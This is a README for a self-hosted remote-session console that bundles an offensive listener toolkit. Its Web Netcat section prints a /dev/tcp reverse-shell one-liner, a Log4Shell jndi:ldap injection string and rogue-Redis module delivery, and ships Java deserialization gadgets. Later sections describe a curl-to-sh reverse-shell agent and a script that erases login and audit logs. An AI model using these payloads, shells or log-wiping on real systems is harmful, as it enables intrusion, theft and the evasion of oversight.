# Remote Connect Manager

**English** | [简体中文](README.zh-CN.md)

[![Docker Pulls](https://img.shields.io/docker/pulls/hktalent/remote-connect-manager)](https://hub.docker.com/r/hktalent/remote-connect-manager)
[![Image Size](https://img.shields.io/docker/image-size/hktalent/remote-connect-manager/latest)](https://hub.docker.com/r/hktalent/remote-connect-manager/tags)
[![License: MIT](https://img.shields.io/badge/license-MIT-blue.svg)](LICENSE)

A self-hosted web console that turns your scattered SSH / VNC / RDP / Telnet targets into cards: click a card and you are operating the remote session right inside the browser. Every card uses the last screenshot of that connection as its background, so you can tell at a glance what state each machine is in.

![Demo](img/demo.jpg)

## Desktop build (macOS / Windows / Linux)

Besides the command-line build, the release page (GitHub Releases) also ships a **desktop build**: the same binary with `--desktop` listens only on a random `127.0.0.1` port and automatically opens the UI in an application window (Chrome/Edge `--app`). Double-click and go.

| Platform | File |
| --- | --- |
| macOS Apple Silicon | `remote-connect-manager-desktop_<version>_darwin_arm64.app.zip` |
| macOS Intel | `remote-connect-manager-desktop_<version>_darwin_amd64.app.zip` |
| Windows x86_64 | `remote-connect-manager-desktop_<version>_windows_amd64.zip` |
| Linux x86_64 / arm64 | `remote-connect-manager-desktop_<version>_linux_{amd64,arm64}.tar.gz` |

- The macOS `.app` is **unsigned** (no Apple Developer certificate): right-click → Open the first time, or run `xattr -dr com.apple.quarantine RemoteConnectManager.app`.
- Data directory: the desktop build uses the per-user config directory by default (macOS `~/Library/Application Support/remote-connect-manager`, Windows `%APPDATA%\remote-connect-manager`, Linux `~/.config/remote-connect-manager`); override it with `RCM_DATA_DIR`. Logs go to `<data dir>/desktop.log` (the Windows build is a console-less exe, so this file is the only place to look).
- Running from source: `go build -o rcm . && ./rcm --desktop`; `RCM_NO_OPEN=1` starts the service without opening a window (CI / headless environments).
- **The command-line mode and Docker are fully preserved**: without `--desktop` it is exactly the original server (`:8080` by default, changeable via `PORT`), and Dockerfile / docker-compose usage is unchanged.

## Quick start (Docker)

The image is published on Docker Hub (`linux/amd64`, tags `latest` / `20261118`, same digest `sha256:6a7c9611…`). One command is enough to run it (RDP / Telnet additionally need `guacd`, see "Docker build"):

```bash
docker run -d --name remote-connect-manager \
  -p 8088:8080 \
  -p 8888:8888 -p 6379:6379 -p 1389:1389 -p 8090:8090 -p 1099:1099 \
  -e NETCAT_PUBLIC_HOST=192.168.0.135 \
  -v "$PWD/data:/app/data" \
  hktalent/remote-connect-manager:latest
```

Open <http://localhost:8088> and the **first visit asks you to create the admin account** (no default credentials). Configuration, keys, screenshots and Web Netcat payloads all live in the mounted `./data`.

## What this project is

When you maintain a handful of Kali / Linux / Windows machines, configuration ends up scattered across clients and you keep re-looking-up IPs, ports and keys. This project turns "register the config + one-click connect + remember the screen" into a single page:

- Backend in Go (Gin + gorilla/websocket): SSH over `golang.org/x/crypto/ssh`, VNC proxied through the noVNC protocol, RDP and Telnet through the Guacamole protocol via `guacd`.
- Frontend is pure static (xterm.js / noVNC / guacamole-common-js); every dependency is vendored into `web/vendor/` and embedded into the binary with `embed.FS`, so it works offline.
- Configuration and keys are stored as JSON under `data/workspaces/<account-id>/` (per-account isolation), with screenshots in the same workspace — mount a volume and your backup is done.
- One codebase, three ways to run it: **desktop build** (`--desktop`, opens an app window), **command-line / server mode** (default `:8080`), and **Docker** (`docker-compose.yml`).

## Features

### Connection management

- SSH / VNC / RDP / Telnet are registered uniformly: name, host, port, username, resolution, authentication method.
- Card grid layout; when a screenshot exists it is used as the card background, otherwise a type icon is shown.
- **Screenshot history slideshow**: every card shows the last frame of that connection, then keeps rotating through the older frames with 14 randomly picked CSS transitions (fade, four-way slide, zoom in/out, flip X/Y, wipe, iris, blur, spin, glitch). Two stacked layers cross-fade so there is no flash of empty card. Each card starts on its own offset so a wall of cards never blinks in sync; the cycle pauses while the tab is hidden.
- **Screenshot retention**: `30` frames per connection by default, kept on disk under `workspaces/<ws>/screenshots/<connID>_<nanoseconds>.png`. Change it in the ⚙ settings dialog (`0` = keep nothing at all: uploads are dropped, existing files are deleted and cards fall back to the type icon). Lowering the number prunes immediately; `POST /api/connections/:id/screenshot` returns the effective `keep` so the UI can react.
- **3D card wall (hold `Ctrl` for ~0.65s)**: the cards are moved — same DOM nodes, so click-to-connect, ⚙ edit and ✕ delete keep working — onto a rotating cylinder (`rotateY(...) translateZ(...)` per card, `preserve-3d` ring). It spins slowly on its own (default 4.5°/s, configurable or set to 0 in settings), pauses while you hover a card, drags to spin, wheel zooms the radius, `←/→` nudge, `Esc`/✕ exits, and clicking a card opens the session and leaves the wall. Back-facing cards are hidden via `backface-visibility`, re-render exits the wall first so no node is ever lost.
- Each card offers "edit configuration" and "delete" at the top-right; clicking the card opens the session window.
- Connections that are in use are highlighted and tagged "running", so you can tell which ones are active.

### SSH sessions

- Key-based and password-based login; with key auth you can pick any private key from the key store.
- Automatic `~/.ssh` scan: `id_rsa`, `id_rsa.pub`, `authorized_keys` and similar files are imported into the key store at startup. Same name + same content is skipped; same name + different content gets a hash suffix instead of overwriting.
- Interactive terminal (xterm.js + PTY); window resizes sync `cols/rows` to the remote side, so `vim`, `htop` and `tmux` all work.
- **Terminal auto-fit**: a `ResizeObserver` watches the session container, so browser resizing, fullscreen toggling and layout changes automatically re-layout and sync the PTY size — no overflow, no blank areas.
- **System clipboard paste**: just press `Cmd+V` (macOS) / `Ctrl+V` (Windows, Linux) inside the session — no context menu. The terminal uses bracketed paste, so full-screen programs like `vim` stay aligned.
- **Terminal copy**: select text with the mouse and press `Cmd+C` (macOS) / `Ctrl+Shift+C` (Windows, Linux) to write it to the system clipboard; `Ctrl+C` still sends SIGINT. Canvas-rendered selection is not a DOM selection, so the browser's native copy cannot grab it — the frontend handles it. VNC / RDP / Telnet have no selectable text layer; copy inside the remote desktop and the text is written back to the local clipboard through the clipboard channel.
- **Server chat (`💬` in the session toolbar)**: opens the chat in a new window whose channel is the **server's NIC MAC address** (read-only lookup, default-route interface preferred, docker/veth/tun skipped), so anyone connected to the same machine lands in the same room without agreeing on a name first; when the MAC cannot be read — or the session is VNC / RDP / Telnet — the channel falls back to `ip:port`. Reuse of the same window per connection; the channel is shown in a toast and in the button tooltip.
- **Top-bar `💬` (always on)**: sits just before the sign-out icon and opens the shared **team room** in a new window — `https://chat.51pwn.com/?cnId=remote-connect-manager&atRd=true&stChat=1` (fixed channel `remote-connect-manager`, read receipts on). Separate window name from the per-server chat, so both can be open at once.

### Connection status and reconnect

- A status light in the session header: **connecting…** (yellow, pulsing) → **connected** (green) → **disconnected** (red). Green means **the first byte from the remote side has arrived** (a WebSocket being open does not count); an SSH authentication failure turns it red immediately and prints `[connection failed] reason`; 12 seconds without any output shows `[connection timeout]`, so you never get "green light but a blank screen".
- **Shortcuts**: `Ctrl+X` closes the current session; `Ctrl+R` reconnects the current SSH session (**it does not hijack** when already connected — `Ctrl+R` stays the shell's `reverse-i-search`; browser reload is also intercepted so you cannot refresh the page by accident).
- After a disconnect the terminal prints `[connection closed, click ↻ to reconnect]` and a **↻** button appears in the toolbar; one click rebuilds the SSH session and the WebSocket with the original config, keeping the terminal buffer and command history.
- **Directory tracking and restore**, calibrated from three sources in order (only the first two are authoritative):
  1. **The path in the prompt** — zsh/Kali's two-line prompt `┌──(root)-[/home/kali]` + `└─#` (newlines and color escapes are skipped), `[~/work]$` (`~` is expanded with the login user's home), bash's `user@host:/home/kali#`, and the minimal shells (alpine ash / busybox) `host:/etc#` (ANSI colors stripped first);
  2. **The output of `pwd`** — after you press Enter on `pwd`, the absolute path on the next line becomes the current directory (more trustworthy than parsing `cd`);
  3. **`cd` tracking from input** — pure local path arithmetic, used only to position the SFTP panel, never written as "last directory".
  The authoritative sources write the directory into "last known directory" and persist it to `data/cwd.json` (it survives disconnects and container restarts), plus a second copy for the SFTP panel.
- **Next login / ↻ reconnect returns to the previous directory**: as soon as the shell emits a prompt (or output is silent for 120 ms, at most 1.5 s), the backend executes one `cd '<directory>'` as **ordinary input** (measured ~70 ms from WebSocket establishment to the command being sent). It sends exactly one command, exactly once: no existence probing, no screen clearing, no command chaining. So the terminal shows nothing but that single `cd` (this is the "push execution" you asked for); if the directory no longer exists the shell itself reports an error and stays in `$HOME`.
- The login process **executes no remote probing commands**: the home directory seed is inferred locally from the username (`root` → `/root`, others → `/home/<user>`); there is no `printf "$HOME"` and no `cd && pwd` validation.
- **No idle disconnects**: the backend sends an SSH `keepalive@openssh.com` every 15 s (a single failure is only logged; **3 consecutive** failures, ~45 s, declare the link dead), and the WebSocket sends both a Ping control frame and an **empty data frame** every 15 s (the empty frame keeps reverse proxies such as nginx from treating the connection as idle — by default they cut it at 60 s). Measured: an idle session stays connected for **7 minutes**.
- The disconnect reason is written to the server log for troubleshooting: `docker logs remote-connect-manager | grep "[ssh"` shows `session ended duration=… reason=keepalive failed 3 times / remote output closed / websocket read failed …`.

### SFTP file management and port forwarding

- **SFTP file management**: click "🗂" in the SSH session toolbar to open the panel — browse directories, go to parent, jump by typing a path, download files, upload files, create directories, delete files/directories. The backend reuses the same key/password authentication and opens an independent SFTP connection on demand, closing it when done.
- **Opens aligned to the shell's pwd**: when the panel starts it first asks for the session's current directory — preferably read from the **prompt** (e.g. zsh's `┌──(root)-[/home/kali]└─#`, `[~/work]$`, ANSI colors already stripped), then from the tracked `cd` input; opening the panel **no longer** runs `cd && pwd` on the remote to validate the path (one less remote command, and no half-typed path falling back to its parent).
- **Opens in the current directory (aligned with `pwd`)**: the panel asks the backend for that SSH session's shell current directory — the backend parses `cd` from the terminal input (supports `cd`, `cd ~/x`, `cd -`, relative paths, quotes, `&&`/`;` chaining, ignoring ESC sequences from arrow keys) and lets the remote validate it with `cd <dir> && pwd`, so **what you see is the output of `pwd`** (symlinks keep the form you typed). If the directory has been deleted it falls back to the nearest existing parent; when there is no session record yet (e.g. you switched directories inside `tmux`) it falls back to `$HOME`.
- **Command history panel**: click "🕘" in the SSH session header — it records the commands you executed in the terminal (a record is the line actually rendered in the terminal when Enter was pressed, so Tab-completed and arrow-key-replayed commands are stored complete; trailing-backslash continuations and multi-line commands with unclosed quotes are merged into one entry, shown with a "multi-line" badge and `⏎`, and clicking inserts the original text with line breaks) (**identical commands are kept once**, re-executing moves them to the top for easy reuse; the last 200 are kept by default and the panel header lets you choose 10–2000), stored per connection in browser localStorage. Clicking an entry **fills** the terminal (without executing), `Shift+click` executes; per-entry ✕ delete, checkbox + "delete selected (n)" batch delete, and clear-all are supported. Batch delete also **removes rows asynchronously without repainting the whole table**, so there is no flicker.
- **Batch selection and deletion**: a checkbox at the start of each row plus a header select-all (with indeterminate state); once selected, "delete selected (n)" appears in the toolbar and removes several files/directories at once; directories are deleted recursively (non-empty ones included).
- **Asynchronous delete without flicker**: deletions are submitted asynchronously; on success only the affected row is removed from the list, **without repainting the table**, so there is no flicker and scroll position plus current path are preserved; the "empty directory" notice only appears when nothing is left. A single failure in a batch does not affect the others — failed rows turn red and hovering the filename shows the reason.
- **SSH port forwarding**: click "⇄" in the SSH session toolbar and pick a direction:
  - **Local forwarding (equivalent to `ssh -L`)**: open a port on **your machine/container** and traffic travels over SSH to the target on the **jump host side**. Example: target `127.0.0.1:3306` (MySQL) → visiting `localhost:20000` on the host reaches the remote MySQL.
    `ssh -L 20000:127.0.0.1:3306 user@jump-host`
  - **Remote forwarding (equivalent to `ssh -R`)**: open a port on the **jump host** and traffic travels back over SSH to a service on **your machine/container**. Example: remote listen `8080`, local target `127.0.0.1:3000` → visiting `localhost:8080` on the jump host reaches port 3000 on your machine.
    `ssh -R 8080:127.0.0.1:3000 user@jump-host`
  - For remote forwarding you choose the remote port; the remote sshd needs `AllowTcpForwarding yes`, and to let machines other than the jump host reach it you also need `GatewayPorts yes` with the listen address set to `0.0.0.0`.
- Routes: `POST /api/tunnels` (`{connection_id, mode:"local"|"remote", remote_host, remote_port}` or `{..., listen_host, listen_port, local_host, local_port}`), `GET /api/tunnels`, `DELETE /api/tunnels/:id`.
- Local ports for forwarding are taken from `TUNNEL_PORT_BASE`–`TUNNEL_PORT_MAX` (default 20000-20010); Docker already maps that range to the host, so `localhost:20000` on the host reaches remote internal services (MySQL, Redis, internal web, …).
- Tunnels live as long as the process; after an application restart they must be created again. Ports are released automatically when the connection drops.
- **Paste / drag-and-drop upload (SSH only)**: drag a file or folder from Finder / Explorer into the SSH session window, or copy it and press `Cmd+V` / `Ctrl+V` in the session — the file lands directly in the remote current directory, with a bottom-right overlay showing per-file progress, success count and failure reasons.
  - Target directory: the current directory of the file panel ("🗂") when it is open, otherwise the account's home (`pwd` semantics, i.e. the SFTP initial directory).
  - Folders are uploaded recursively with subdirectories created automatically; same-name files are overwritten.
  - Paste first checks whether the clipboard holds files; if so it uploads instead of pasting text. The drag overlay only appears when files are actually carried.
  - Browser compatibility: drag-and-drop supports files and folders in Chrome / Edge / Safari; Firefox can drag files but not folders (no `webkitGetAsEntry`); Chrome is unreliable for "copy a file in Finder then paste", so drag-and-drop is recommended.
  - VNC / RDP / Telnet have no file channel; pasting files in those sessions suggests using SSH or the shared drive instead.
- **Drag out to download**: files in the file panel can be dragged to the desktop or a folder in Finder / Explorer and are saved on release. This relies on the browser's `DownloadURL`; supported in Chrome / Edge, not in Safari / Firefox.
- **Sync to a local directory**: click "sync to local", pick a local folder, and the current remote directory is written recursively into a same-named subdirectory (preserving hierarchy and empty directories); a bottom-right overlay shows progress and failures, closing it cancels. Built on the File System Access API, so Chrome / Edge only (requires HTTPS or localhost). The directory is written once; no continuous sync relationship is created.

### File and clipboard capability matrix

| Capability | SSH | RDP | VNC | Telnet |
| --- | --- | --- | --- | --- |
| Upload | drag & drop / paste / "🗂" panel upload | "⇪" writes to the shared drive | none | none |
| Download | panel download, drag out to desktop, sync to local | shared drive panel download, drag out, sync to local | none | none |
| Copy text to local | select then `Cmd+C` / `Ctrl+Shift+C` | copy inside the remote desktop, written back automatically | copy inside the remote desktop, written back automatically | same as RDP |
| Paste local text to remote | `Cmd+V` / `Ctrl+V` | same | same | same |

> Browsers do not allow a page to write arbitrary files / folders into the system clipboard, so "copy a file on the remote side, then paste it in the local Finder / Explorer" is impossible on the web. The equivalents are "drag out to download" and "sync to local" in the file panel.

### Key management

- Key list: name, source (which `~/.ssh` file), creation time, public key content.
- Generate a new key, import a key, rescan `~/.ssh`, one-click copy of the public key.
- Keys are editable: rename, change the private key body, change the public key. Renaming updates every connection that references the key; changing the body validates that it is a legitimate private key.
- Encrypted private keys (with a passphrase) are detected: the list marks them "(encrypted)", and you enter the passphrase in the password field when connecting.

### Web Netcat (port listeners / reverse shells / signature-based responses)

Manage a set of TCP listeners right in the browser: treat incoming connections as reverse-shell terminals, or answer with an Exp payload automatically based on "request signature → payload" rules.

- **Entry points**: three ways to create a listener — ① the toolbar's "+ new connection" with type "Netcat listener (Web Netcat)", configuring listen port, mode, auto command set and rules in the dialog; ② "+ new listener" inside the toolbar's "network listeners" dialog (with the full set of advanced parameters); ③ after saving, a listener appears in the card area like any other connection, with start/stop / edit / delete on the card and a click-through to listener details and the session terminal.
- **Listener management**: any port, any mode; create / edit / start / stop / delete. Configuration persists in `data/netcat.json`; listeners with "start immediately after saving" are restored automatically when the service restarts. Two listeners cannot share a port, and a bind failure shows the reason in the UI.
- **Multi-session windows**: every incoming connection is a session, and every session gets its **own floating window** — several reverse shells can be operated at the same time, each with an independent xterm. Windows are draggable, resizable (bottom-right corner), stack by click order, and can be tiled into a grid with "tile windows" (or cascaded), and each window maximizes to full screen and restores to its previous geometry — the □ button, a double-click on the title bar, or `Esc` when nothing else is open. A newly arrived connection pops its window automatically (toggle it with "auto-open new sessions"); closing a window keeps the TCP session alive, "kill session" closes it. On open a window replays that session's earlier output (up to 512 KB) and then streams bidirectionally in real time. Each window also has a command input box that sends on Enter (falling back to REST `exec` when the WebSocket is unavailable).
- **Auto command set** (`shell` mode): commands are sent automatically after the connection is established, one per line:
  - `id` — send immediately;
  - `uname -a | 300` — wait 300 ms before sending;
  - `cat /etc/passwd @ \$` — wait until the output matches the regex `\$` before sending (10 s maximum by default).
  - Newlines are appended automatically; every send is written to the event stream for later review.
- **Rule engine (the core)**: one listener can carry any number of rules; whichever matches first pushes its payload:
  - Match types: `contains` (substring, default), `prefix` (start of the connection), `suffix`, `regex`, `hex` (hex bytes such as `00 01 02`);
  - The match window is 4 KB by default and **matches across TCP fragments** (e.g. `exp.` first and `so` later); the window is cleared after a hit so the same bytes do not trigger twice, while new data can match again;
  - Payload sources: `text`, `base64`, `file` (a file under `data/netcat-payloads/`, such as `exp.so`, `Exploit.class`, `gadget.jar`);
  - Send wrapping: as-is, or `bulk` (Redis protocol `$<len>\r\n...\r\n`, used to deliver modules / RDB);
  - Per-connection hit limit, delay before sending after a hit, and whether to close after sending are all configurable per rule;
  - Every hit and push is recorded on the "events" tab (time, source IP, matched rule, bytes sent).
- **Built-in service responses** (protocol-level answers layered on top of the rules, both can be active at once):

| Mode | Built-in behaviour |
| --- | --- |
| `shell` | reverse-shell terminal: browser interaction + auto command set |
| `raw` | send a banner only, answer by rules — good for honeypots / generic ports |
| `redis` | Rogue server: `PING → +PONG`, `REPLCONF/AUTH/SELECT/... → +OK`, `INFO` returns faked information, `PSYNC → +FULLRESYNC` plus the default payload; together with rules (signature `exp.so` / `PSYNC`, wrapping `bulk`) this delivers the `exp.so` module |
| `ldap` | a minimal LDAPv3: `BindRequest → success`, `SearchRequest → SearchResultEntry` (`javaClassName` / `javaFactory` / `javaCodeBase` / `javaReferenceAddress` / `javaSerializedData`) + `SearchResultDone`; a Referral (`resultCode 10`) can also be configured so the client reconnects to another LDAP/RMI |
| `rmi` | replies with the `JRMI` protocol header, then sends the configured raw payload (base64 or file) once the client talks — good for delivering serialized gadgets |
| `http` | JNDI CodeBase service: serves files from `data/netcat-payloads/` by request path (`.class` as `application/java-vm`, `.jar` as `application/java-archive`), with a configured fixed response when nothing matches |

- **Payload file management**: "payload files" at the top-right of the page lets you upload / delete binary payloads; rules and service responses reference them by filename, no restart needed.
- **Typical usage**:

```bash
# 1) Reverse shell: listen on 8888 (shell mode), run on the target
bash -c 'bash -i >& /dev/tcp/<server-ip>/8888 0>&1'

# 2) Redis Rogue: listen on 6379 (redis mode), rule "exp.so request" → file exp.so, wrapped bulk
#    after the victim runs redis-cli SLAVEOF <server-ip> 6379, the module lands in its working directory

# 3) Log4Shell / JNDI:
#    - ldap listener 1389: javaCodeBase=http://<server-ip>:8081/
#    - http listener 8081: serve_payload_dir=true, upload Exploit.class
#    - inject ${jndi:ldap://<server-ip>:1389/Exploit} at the trigger point
```

#### Listener configuration fields (`data/netcat.json`)

Everything the UI can configure can also be edited directly in the JSON (refresh the page after editing; running listeners restart with the new config):

```json
{
  "listeners": [
    {
      "name": "Redis Rogue (6379)",
      "bind": "0.0.0.0",
      "port": 6379,
      "mode": "redis",
      "auto_start": true,
      "rules": [
        { "name": "exp.so request", "enabled": true, "match_type": "contains",
          "pattern": "exp.so", "payload_type": "file", "payload_file": "exp.so",
          "wrap": "bulk", "delay_ms": 50, "close_after": true },
        { "name": "PSYNC replication", "enabled": true, "match_type": "contains",
          "pattern": "PSYNC", "payload_type": "file", "payload_file": "exp.so", "wrap": "bulk" },
        { "name": "HELLO probe", "enabled": true, "match_type": "hex",
          "pattern": "48 45 4c 4c 4f", "payload_type": "text", "payload": "+PONG\r\n" }
      ]
    }
  ]
}
```

Listener (`listeners[]`) fields:

| Field | Description |
| --- | --- |
| `id` / `name` | unique ID (generated) / display name |
| `bind` / `port` | bind address (default `0.0.0.0`) / port, 1-65535, only one listener per port |
| `mode` | `shell` / `raw` / `redis` / `ldap` / `rmi` / `http` |
| `auto_start` | start listening automatically when the service starts (container restarts included) |
| `banner` | content sent immediately after a connection is established, `\n` escapes supported |
| `auto_cmds` | `shell` only: `cmd`, `delay_ms`, `wait_for` (regex, wait for output to match before sending), `max_wait_ms` (10 s default) |
| `rules` | array of rules, see below; any number per listener, hits are independent |
| `max_conns` / `initial_delay_ms` | concurrent connection limit / delay before the first send |
| `java_code_base` / `java_class_name` / `java_factory` | `ldap`: CodeBase and class name returned to the client, CodeBase looks like `http://<ip>:<port>/` |
| `jndi_ref_address` / `java_serialized_payload` / `ldap_referral` | `ldap`: `javaReferenceAddress` / `javaSerializedData` (base64) / when non-empty a Referral is returned (resultCode 10) |
| `payload` / `payload_file` | `rmi`: base64 payload or payload filename sent after the client talks (file wins) |
| `http_status` / `http_content_type` / `http_body` / `serve_payload_dir` | `http`: fixed response, and whether to serve files from the payload directory by request path |

Rule (`rules[]`) fields:

| Field | Description |
| --- | --- |
| `enabled` | disable it and it no longer matches, the config is kept |
| `match_type` | `contains` (default) / `prefix` / `suffix` / `regex` / `hex` |
| `pattern` | the signature; for `hex`, space-separated hex bytes such as `00 01 02` |
| `ignore_case` | case-insensitive (applies to `contains` / `prefix` / `suffix` / `regex`) |
| `window` | rolling window size in bytes for matching, 4096 by default; matches across TCP fragments |
| `payload_type` / `payload` / `payload_file` | `text` / `base64` / `file` (files live in `data/netcat-payloads/`) |
| `wrap` | empty = send as-is; `bulk` = Redis bulk string `$<len>\r\n<payload>\r\n` |
| `send_times` | how many times a rule may hit per connection, `0` = unlimited |
| `delay_ms` | milliseconds to wait after a hit before sending |
| `close_after` | close the connection after sending |

> Attaching both an "`exp.so` request" and a "`PSYNC`" rule to one listener is the standard way to deliver a module through Redis Rogue; adding a `hex` rule also covers binary protocol probing.

#### Built-in Exp payloads (`payloads/`)

The repository ships a set of ready-to-use exp payloads; they are copied to `data/netcat-payloads/` at startup (existing files are kept, so your uploads are never overwritten), and rules / LDAP / RMI can reference them by filename:

| File | Purpose |
| --- | --- |
| `exp.so` | Redis Rogue module (x86-64 ELF; after `MODULE LOAD ./exp.so` you can use `shell.exec "command"`), shipped with `exp.c.example` / `exp.so-README.md` |
| `Exploit.class` | JNDI remote class (Log4Shell and other LDAP/RMI injections, downloaded and executed straight from the CodeBase) |
| `JNDIObject.class` / `FileDownloader.class` | ObjectFactory / remote downloader classes for LDAP References |
| `spark-rce.jar` / `yaml-rce.jar` | scenarios where the CodeBase points at a jar (`javaCodeBase=.../jar` + `javaClassName`) |
| `cc1` / `cc6` / `cc9` / `cb1` | Java deserialization gadgets (CommonsCollections / CommonsBeanutils), sent directly in RMI mode |
| `JRMPClient2_LdapUrl` | JRMPClient payload (makes the target call back to a chosen LDAP) |

Seed listeners (created on first start; redis / ldap / http / rmi start automatically, the reverse shell must be started manually):

| Port | Mode | Preconfigured |
| --- | --- | --- |
| 8888 | shell | auto-sends `id` / `uname -a` / `pwd`, browser terminal takes over |
| 6379 | redis | Rogue responses + two rules (`exp.so` request, `PSYNC`) → file `exp.so`, `bulk` wrapping |
| 1389 | ldap | JNDI Reference: `javaClassName/javaFactory=Exploit`, `javaCodeBase=http://$NETCAT_PUBLIC_HOST:8090/` |
| 8090 | http | JNDI CodeBase file service (`/Exploit.class`, `/exp.so` served by path) |
| 1099 | rmi | replies with the `JRMI` header then sends the `cc6` serialized payload (point it at another file to change the gadget) |

- `NETCAT_PUBLIC_HOST`: the externally visible host used to build the LDAP `javaCodeBase`, `127.0.0.1` by default; when attacking from a container or LAN, set it in `.env` or the environment to a local IP the target can reach, e.g. `NETCAT_PUBLIC_HOST=192.168.0.123`.
- The Docker deployment already maps `8888 / 6379 / 1389 / 8090 / 1099` and `9000-9010`; change `docker-compose.yml` together if you change ports.

### Cloud shell over a tunnel (cloudflared + GitHub Actions)

Map a public hostname (default `rsh.51pwn.com`) to a local listening port through cloudflared, auto-create a public repo with your local GitHub account, and push a tag so an Actions runner dials back with a pty running `bash -li`. The **Cloud Shell** panel opens one independent web terminal per reverse shell, with `vi` / `top` / `more` shortcuts, colors and column width matching a real SSH login.

![Cloud shell panel after one-click start](img/rsh-demo.png)

#### P2P Web Reverse Shell in depth

No public IP and no inbound port on your router or firewall: browser ⇄ this service ⇄ Cloudflare tunnel ⇄ peer, both ends dial out, so no shell ever listens on the public internet. The peer dials its shell back and you drive it in a full terminal in the browser — hence **P2P Web Reverse Shell**.

**Why use it (benefits)**

- **Protect yourself / privacy**: you never expose your own IP or host. A GitHub public throwaway repo's Actions runner acts as the middle platform — the peer only sees the Cloudflare tunnel and your browser only talks to your service; the temp repo is deleted automatically once all web terminals are closed.
- **About 3 hours of continuous operation per connection**: the session lives in the runner's workflow, good for long debugging or operations sessions; the real limit depends on GitHub's per-job limit and the workflow's `timeout-minutes`, which you can adjust.
- **True P2P reverse shell**: both ends dial out. Any private-LAN machine that can reach Cloudflare outbound can dial back to your mapped hostname and form a p2p-reverse-shell — works behind multiple NAT layers, without a public IP or any inbound port.
- **One command on any host**: `curl -fsSL https://r18.51pwn.com | sh`, no preinstalled agent; cloudflared is downloaded when missing.
- **Full terminal fidelity**: `vi`, `top`, `more` and `htop` keep their shortcuts, colors and column width exactly like SSH.
- **Concurrent and isolated**: up to 120 reverse shells, each in its own floating terminal.
- **Burn-after-disconnect + one-click cleanup**: sessions and their cached output are wiped 10 seconds after closing; the “Clean” button pushes the cleanup script from the Scripts Center to that window.
- **No secrets stored**: gh tokens and cloudflared credentials stay only in the environment you choose.

```text
browser (xterm.js)
   ⇅  WebSocket  /ws/rsh/:id
this service (listening 0.0.0.0:4433)
   ⇅  Cloudflare Tunnel: rsh.51pwn.com → tcp://host.docker.internal:4433
peer: cloudflared access tcp  +  bash -li / sh -li on a pty
```

**Three ways to start**

| Way | What happens | When to use |
| --- | --- | --- |
| One-click in the panel | “Cloud Shell → One-click start & connect”: listen → start cloudflared (optional) → create a public temp repo → write workflow + pty agent → push tag → runner dials back | Use a free GitHub Actions runner as the peer |
| One command on any host | `curl -fsSL https://r18.51pwn.com \| sh` | You can already execute commands on a Linux / macOS host |
| Push a tag manually | Reuse the same workflow in your own repo and push a `rsh-*` tag | Pin it to your own repo or self-hosted runner |

**What the peer script does** ([`scripts/rsh-agent.sh`](scripts/rsh-agent.sh), served by this app on `r18.51pwn.com` for every path)

1. `cloudflared access tcp --hostname <tunnel host> --url 127.0.0.1:<temp port>` maps the remote tunnel to a loopback port — no root, nothing listening publicly;
2. spawns `sh -li` with `pty.fork()` (falls back to `socat EXEC:...,pty` when python3 lacks the `pty` module) and bridges it to that TCP socket;
3. sets `TERM=xterm-256color`, `COLORTERM=truecolor`, `LANG=C.UTF-8`, `PAGER=less`, `LESS=-R` and sends `stty rows/cols` for the browser size — that is why `vi`, `top`, `more` and `htop` keep their shortcuts, colors and column width exactly like an SSH login;
4. cleans up cloudflared on exit or Ctrl-C, and downloads cloudflared automatically when missing.

**Concurrency**: every reverse shell is an independent TCP session (up to 120) with its own floating web terminal. Each window is bound to its session ID, so “Clean” on a window only pushes to that window, and it still maps correctly after a reconnect.

**Burn after disconnect**: 10 seconds after a connection closes, the server drops the session and wipes its cached output; the web list also stops showing closed connections right away.

**One-click trace cleanup**: the “Clean” button (top-right of SSH terminals, title bar of Netcat / reverse-shell windows) pushes the `clean-traces` script from the Scripts Center to that terminal — base64 chunks into a remote temp file, executed, then deleted. Edit it once in the Scripts Center and every terminal uses the new version; it covers shell/tool history, `wtmp`/`btmp`/`lastlog`, distro log paths, journald and audit, and only touches the current user when not root.

**Requirements (all of them)**

| Requirement | Purpose | Default / how |
| --- | --- | --- |
| Cloudflare account + one named tunnel | Carries public traffic back to this service; needs a tunnel token or credentials JSON (never stored by this app) | `cloudflared tunnel create <name>` |
| TCP hostname for shells | Dedicated subdomain for reverse shells | `rsh.51pwn.com`, ingress `tcp://host.docker.internal:4433` |
| HTTP hostname for the script | Serves the one-command agent script on every path | `r18.51pwn.com`, ingress `http://host.docker.internal:8088` |
| DNS records for both | Both must point at the tunnel (a proxied CNAME to `<tunnel-id>.cfargotunnel.com` on Cloudflare) | `cloudflared tunnel route dns <tunnel> <host>` |
| Docker (container deployments) | Publish `4433` (shells) and `8088` (web + script); mount `/var/run/docker.sock`; add `extra_hosts: host.docker.internal:host-gateway` | see `docker-compose.yml` |
| GitHub CLI (one-click mode only) | Create repo, write workflow, push tag, delete repo | `gh auth login` with `repo`, `workflow`, `delete_repo` |
| Target host | Runs the agent script | `curl` + `sh` plus `python3` (with pty) or `socat`; cloudflared is downloaded when missing |

**Not required**: public IP, router port forwarding, inbound firewall rules.

Notes:

- In Docker the image ships neither gh nor cloudflared: mount `/var/run/docker.sock` and set “Where gh / cloudflared run” to `docker exec in another container`, pointing at a container that has both installed and `gh auth login` done. In that case the tunnel origin must use `host.docker.internal`, not `127.0.0.1`.
- The listening port (default 4433) must match the rsh hostname ingress; if you change it, update the ingress and restart cloudflared.
- When the hostname is behind Cloudflare Access, pass `CF_ACCESS_CLIENT_ID` / `CF_ACCESS_CLIENT_SECRET` to the agent script, or store them as repository secrets for the workflow.

> ⚠️ This is equivalent to handing a machine shell to a browser. Use it only on hosts you are explicitly authorised to access, and protect the hostname with a Cloudflare Access service token or an origin restriction.

**cloudflared setup**: tunnel creation, both hostnames and DNS, origin address selection, self-tests and troubleshooting live in the standalone doc “[Cloudflared tunnel setup](docs/cloudflared.md)” ([中文](docs/cloudflared.zh-CN.md)). The minimal config is just these two ingress rules (before `http_status:404`; restart cloudflared after editing):

   ```yaml
   - hostname: rsh.51pwn.com
     service: tcp://host.docker.internal:4433
   - hostname: r18.51pwn.com
     service: http://host.docker.internal:8088
     originRequest:
       httpHostHeader: r18.51pwn.com
   ```

